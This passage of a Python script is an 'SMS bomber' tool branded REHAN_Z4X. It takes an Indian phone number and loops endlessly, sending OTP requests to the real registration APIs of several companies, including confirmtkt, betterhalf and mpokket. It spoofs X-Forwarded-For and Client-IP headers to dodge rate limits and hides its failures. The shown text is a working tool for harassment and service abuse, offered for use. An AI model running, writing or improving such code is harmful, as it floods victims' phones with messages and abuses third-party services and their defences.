    {"url": lambda phone: f"https://securedapi.confirmtkt.com/api/platform/registerOutput?mobileNumber={phone}", "method": "GET", "headers": {}, "data": None},
    {"url": "https://api.betterhalf.ai/v2/auth/otp/send/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"mobile":"{phone}","isd_code":"91"}}'},
    {"url": "https://api.charzer.com/auth-service/send-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"mobile":"{phone}","appSource":"CHARZER_APP"}}'},
    {"url": "https://nma.nuvamawealth.com/edelmw-content/content/otp/register", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"mobileNo":"{phone}","emailID":"test@example.com"}}'},
    {"url": "https://web-api.mpokket.in/registration/sendOtp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"mobile":"{phone}"}}'},
]

async def make_api_call(session, url, method, headers, data=None):
    try:
        if method.upper() == "POST":
            async with session.post(url, headers=headers, data=data, timeout=3) as response:
                status = response.status
                print(f"{Fore.GREEN}[SUCCESS] {url} - Status: {status}{Style.RESET_ALL}")
        elif method.upper() == "GET":
            async with session.get(url, headers=headers, timeout=3) as response:
                status = response.status
                print(f"{Fore.GREEN}[SUCCESS] {url} - Status: {status}{Style.RESET_ALL}")
        else:
            print(f"{Fore.RED}[ERROR] Unsupported method: {method}{Style.RESET_ALL}")
    except Exception as e:
        # Suppress error printing to avoid clutter, or uncomment to debug
        # print(f"{Fore.RED}[ERROR] {url} - Failed: {str(e)}{Style.RESET_ALL}")
        pass

async def send_requests(phone, ip_address="103.159.84.134"):
    global running
    async with aiohttp.ClientSession() as session:
        while running:
            tasks = []
            for config in API_CONFIGS:
                headers = config["headers"].copy()
                # Inject IP headers
                headers["X-Forwarded-For"] = ip_address
                headers["Client-IP"] = ip_address
                
                # Handle dynamic headers (Content-Length, Timestamp) if they are callable
                if callable(headers.get("Content-Length")):
                    data = config["data"](phone) if config["data"] else None
                    headers["Content-Length"] = headers["Content-Length"](data)
                if callable(headers.get("Timestamp")):
                    headers["Timestamp"] = headers["Timestamp"]()
                
                # Resolve URL and Data
                url = config["url"](phone) if callable(config["url"]) else config["url"]
                data = config["data"](phone) if config["data"] else None
                
                tasks.append(make_api_call(session, url, config["method"], headers, data))
            
            await asyncio.gather(*tasks, return_exceptions=True)
            await asyncio.sleep(0.1) # Prevent CPU hogging

def display_banner():
    os.system('cls' if os.name == 'nt' else 'clear')
    print(f"{Fore.CYAN}===== WELCOME REHAN_Z4X BOMBER ====={Style.RESET_ALL}")
    print(f"{Fore.YELLOW}TELEGRAM:- @REHANXMODSOWNER | REHAN MALIK {Style.RESET_ALL}")

def stop_script():
    global running
    running = False
    print(f"{Fore.YELLOW}[INFO] Stopping REHAN_Z4X X BOMBER SEAMLESS ULTRA FAST...{Style.RESET_ALL}")

async def main():
    display_banner()
    phone = input(f"{Fore.CYAN}Enter phone number (without +91): {Style.RESET_ALL}")
    if not phone.isdigit() or len(phone) != 10:
        print(f"{Fore.RED}[ERROR] Invalid phone number! Must be 10 digits.{Style.RESET_ALL}")
        return
    print(f"{Fore.YELLOW}[INFO] Starting REHAN_Z4X X BOMBER SEAMLESS ULTRA FAST for {phone}... Press Ctrl+C to stop.{Style.RESET_ALL}")
    try:
        await send_requests(phone)
    except KeyboardInterrupt:
        stop_script()

if __name__ == "__main__":
    asyncio.run(main())
